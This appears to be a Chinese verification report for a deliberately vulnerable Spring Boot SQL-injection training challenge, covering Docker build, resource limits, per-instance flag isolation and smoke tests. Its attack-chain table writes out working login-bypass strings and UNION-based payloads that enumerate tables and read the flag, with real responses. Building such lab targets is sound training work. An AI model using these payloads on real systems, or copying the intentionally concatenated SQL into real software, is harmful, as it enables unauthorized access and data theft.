# sqli-java-spring 验证报告

> 验证日期：2026-12-29（Asia/Shanghai）
> 验证对象：`challenges/sqli-java-spring`（漏洞版，按《调度需求文档》交付）
> 结论：**全部通过**。镜像可在无构建期外网访问的条件下完成构建；实例在 768MB 内存限制、非 root 用户下正常启动；两条 SQL 注入路径、flag 自举注入、`/verify` 通关校验、双实例 flag 隔离均经真实请求验证，真实浏览器截图已归档。

## 1. 环境

| 项目 | 版本 / 值 |
|---|---|
| 宿主机 | Windows 11，工作目录 `C:\Users\吴江涛\Documents\Web安全靶场-题目A` |
| Docker | 29.10.2（Docker Desktop，Linux 容器，WSL2） |
| Docker Compose | v5.8.1 |
| 构建镜像内运行环境 | Eclipse Temurin JRE 17.0.21.1（Ubuntu 22.04 jammy）+ MySQL Community Server 8.4.13 |
| 应用 | Spring Boot 3.3.5，内嵌 Apache Tomcat 10.1.31，Java 17 字节码（宿主用 JDK 21.0.2、Maven 3.9.9 编译） |
| 冒烟测试 | Python 3.14（仅标准库） |
| 截图浏览器 | Microsoft Edge（`playwright-core` 无头驱动，视口 1440×1000，zh-CN） |

## 2. 镜像构建

构建过程中 Docker 容器访问 Maven Central / Ubuntu 软件源的网络均不稳定（TLS 握手失败、502），因此最终交付采用**不依赖容器内联网**的构建方式：

- 宿主机用 Maven 3.9.9 + 阿里云 Maven 镜像从 `src/` 构建可执行 JAR，产物复制为 `app/sqli-java-spring.jar`（23,482,236 字节），Maven 输出 `BUILD SUCCESS`。
- `Dockerfile` 第二阶段以本地 `eclipse-temurin:17-jre-jammy` 为基础，从本地官方 `mysql:8.4` 镜像复制 `mysqld`、`mysql`、`mysqladmin`、`mysqldump`、MySQL 私有库/插件、`share/mysql-8.4` 及依赖共享库；不执行 `apt`、`mvn` 等联网步骤。
- `docker compose --progress plain build` 成功；镜像 `cns-range/sqli-java-spring:latest` 大小 **670MB**。

> 说明：默认多阶段在线构建（阶段内 `apt install mysql-server` + `mvn package`）因本次 Docker 出网故障未能完成，已从交付 Dockerfile 中移除，避免组员2 在相同网络环境下构建失败；源码与 JAR 同时交付，保证可追溯与可重建。

## 3. 启动与资源验证

`docker compose up -d`（默认开发 FLAG）后的 `docker compose logs` 关键行：

```text
[entrypoint] initializing MySQL data directory (first boot)...
[entrypoint] MySQL data directory initialized.
[entrypoint] starting embedded MySQL on 127.0.0.1:3306 ...
[entrypoint] MySQL is ready.
[entrypoint] bootstrapping instance flag into MySQL table secret_flags (value hidden)...
[entrypoint] flag bootstrap complete.
[entrypoint] starting Spring Boot application on 0.0.0.0:8080 ...
... Starting SqliApplication v1.0.0 using Java 17.0.21.1 with PID 130 (/app/app.jar started by range in /app)
... Tomcat initialized with port 8080 (http)
... Started SqliApplication in 3.892 seconds (process running for 4.579)
```

`GET /healthz` → `HTTP 200 {"status":"UP","db":"UP"}`；`docker compose ps` → `Up 20 seconds (healthy)`。

`docker top` 进程（均为非 root）：

```text
USER  PID  PPID  RSS(KB)  COMMAND
10001 3823 3800  3756     entrypoint.sh
10001 3925 3823  1796     entrypoint.sh
10001 3927 3925  153116   mysqld
10001 3990 3823  155700   java
```

30 个并发健康检查请求后：

```text
name=sqli-java-spring-app-1 mem=250.1MiB / 768MiB memPerc=32.57% cpu=0.94% pids=77
```

更新浅色简洁页面后重新构建 JAR/镜像、重建容器并重跑完整冒烟测试：20/20 通过；容器内存仍稳定在约 300MiB / 768MiB 量级，无 OOM。

重启验证：`docker compose restart` 后约 6 秒恢复 `healthy`，`POST /verify {"flag":"flag{dev_sqli_java_spring_2026}"}` → `{"passed":true}`；未重新初始化数据目录。

## 4. 攻击链与通关接口

以下为真实请求响应摘录（默认开发 FLAG 为 `flag{dev_sqli_java_spring_2026}`）：

| 步骤 | 请求 | 实际响应 |
|---|---|---|
| 未登录访问 | `GET /api/assets?id=1` | `401 {"error":"未登录或会话已过期"}` |
| 错误密码 | `POST /login username=analyst&password=wrongpass` | `302 Location: /?error=1` |
| 登录绕过 | `POST /login username=admin' or '1'='1&password=whatever` | `302 Location: /dashboard`，下发 `JSESSIONID` |
| 会话身份 | `GET /api/me`（带 Cookie） | `{"id":1,"username":"admin","displayName":"系统管理员","role":"ADMIN"}` |
| 正常查询 | `GET /api/assets?id=1` | `count=1`，`asset_name=核心业务网关`，`query=SELECT id, asset_name, category, owner FROM assets WHERE id = 1` |
| 报错探测 | `GET /api/assets?id=1'` | `500`，`detail` 为 `You have an error in your SQL syntax ... near ''' at line 1`，`query` 回显拼接语句 |
| 列数探测 | `?id=1 ORDER BY 4-- -` / `?id=1 ORDER BY 5-- -` | 前者 200；后者 500 `Unknown column '5' in 'order clause'` → 4 列 |
| 表名枚举 | `?id=-1 UNION SELECT 1,GROUP_CONCAT(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -` | `asset_name = "assets,secret_flags,users"` |
| 列名枚举 | `?id=-1 UNION SELECT 1,GROUP_CONCAT(column_name),3,4 FROM information_schema.columns WHERE table_schema=database() AND table_name='secret_flags'-- -` | `asset_name = "flag,id"` |
| UNION 取 flag | `?id=-1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -` | `{"query":"SELECT ... WHERE id = -1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -","count":1,"data":[{"id":1,"asset_name":"flag{dev_sqli_java_spring_2026}","category":"3","owner":"4"}]}` |
| `/verify` 错误值 | `POST /verify {"flag":"flag{wrong}"}` | `200 {"passed":false}` |
| `/verify` 正确值 | `POST /verify {"flag":"flag{dev_sqli_java_spring_2026}"}` | `200 {"passed":true}` |
| `/verify` 缺失字段 | `POST /verify {"foo":"bar"}` / `{}` | `200 {"passed":false}` |
| JSON 登录正常账号 | `POST /api/login {"username":"analyst","password":"analyst123"}` | `200 {"success":true,"user":{"id":2,"username":"analyst","displayName":"资产分析员","role":"ANALYST"}}` |
| JSON 登录错误密码 | `POST /api/login {"username":"analyst","password":"bad"}` | `401 {"success":false,"message":"用户名或密码错误"}` |
| 其他登录 payload | `admin' -- `、`' OR 1=1 -- `、`admin' or '1'='1'#` | 均返回 `admin / ADMIN` 会话 |

> 过程中的一次 `400 Bad Request` 是 Windows PowerShell 向 `curl.exe -d` 传 JSON 时丢失了双引号（服务器日志为 `HttpMessageNotReadableException: JSON parse error: Unexpected character ('f')`），不是应用缺陷；改用 `Invoke-WebRequest`/`Invoke-RestMethod` 后上述 `/verify` 用例全部符合预期。

## 5. 双实例独立 FLAG 隔离

在实例 A（默认项目，宿主端口 8080，开发 flag）运行的同时，执行：

```powershell
$env:FLAG = 'flag{custom-instance-b-9f3a7c2e}'
$env:HOST_PORT = '18081'
docker compose -p sqli-custom up -d --no-build
```

结果：

| 检查 | 实际结果 |
|---|---|
| 两个实例并存 | `sqli-java-spring-app-1 Up (healthy) 0.0.0.0:8080->8080/tcp`；`sqli-custom-app-1 Up (health: starting) 0.0.0.0:18081->8080/tcp` |
| 实例 B 启动耗时 | 约 14 秒后 `/healthz` 200 |
| 实例 B 登录绕过 + UNION | `asset_name = flag{custom-instance-b-9f3a7c2e}`（读取到注入值，而非默认值） |
| 实例 B `/verify` 自定义 flag | `{"passed":true}` |
| 实例 B `/verify` 开发默认 flag | `{"passed":false}` |
| 实例 A `/verify` 实例 B 自定义 flag | `{"passed":false}` |
| 清理 | `docker compose -p sqli-custom down` 成功，实例 A 保持运行 |

这验证了「每个实例独立注入 flag、不写死、不串用」的调度核心要求。

## 6. 自动化冒烟测试

命令：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:8080 --expected-flag "flag{dev_sqli_java_spring_2026}"
```

更新页面后结果：**20/20 通过**，退出码 0。完整输出见 [`smoke-test-output.txt`](smoke-test-output.txt)。脚本另通过真实表单提交验证了错误密码拒绝、登录绕过跟随重定向后落地 `/dashboard` 且持有 `JSESSIONID`、退出后 `/api/me` 返回 401，并新增断言确认仪表盘 HTML 不包含“管理员公告”“secret_flags”“本次实际执行的 SQL”“原始响应”等提示内容。

## 7. 真实页面截图

由 Microsoft Edge 无头浏览器实际访问 `http://127.0.0.1:8080` 生成，页面 JS 真实调用 `/api/login`（表单 `/login`）、`/api/me`、`/api/assets`：

1. [`01-login.png`](01-login.png)：浅色简洁的「账号登录」页面，与 XSS 场景统一风格（`#f4f6f9` 背景、白色卡片、蓝色按钮、顶部简洁品牌栏）。
2. [`02-admin-dashboard-sqli-bypass.png`](02-admin-dashboard-sqli-bypass.png)：用户名 `admin' or '1'='1` 登录后的浅色「资产查询」页面，右上角显示 `系统管理员（admin）`；页面只有资产编号搜索与结果表格，没有管理员公告、表名、实际执行的 SQL 或原始 JSON 调试区。
3. [`03-union-injection-result.png`](03-union-injection-result.png)：资产编号输入 `-1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -` 后，表格「资产名称」列显示 `flag{dev_sqli_java_spring_2026}`（`分类=3`、`负责人=4` 为占位值）；页面不显示 SQL，flag 由平台或 `/verify` 提交。

## 8. 验证结论

对照组员1 交付要求与《调度需求文档》：

- [x] 漏洞应用源码（Java / Spring Boot，独立编写，登录拼接 + 资产查询拼接两个注入点）
- [x] Dockerfile（单容器内置 MySQL，非 root，768MB 限制下实测）
- [x] `docker-compose.yml`（统一入口，服务名 `app`，`FLAG` 环境变量注入，`/verify` 可转发）
- [x] `meta.json`（字段、ID、端口、内存、`verifyPath` 等符合调度契约）
- [x] `flag.txt`（开发默认值，生产由调度器覆盖）
- [x] `/verify` 通关校验（正确/错误/缺失值均已验证）
- [x] README（漏洞说明、攻击步骤、修复对照、验证截图与证据）
- [x] 多实例并发下的独立 flag 隔离验证
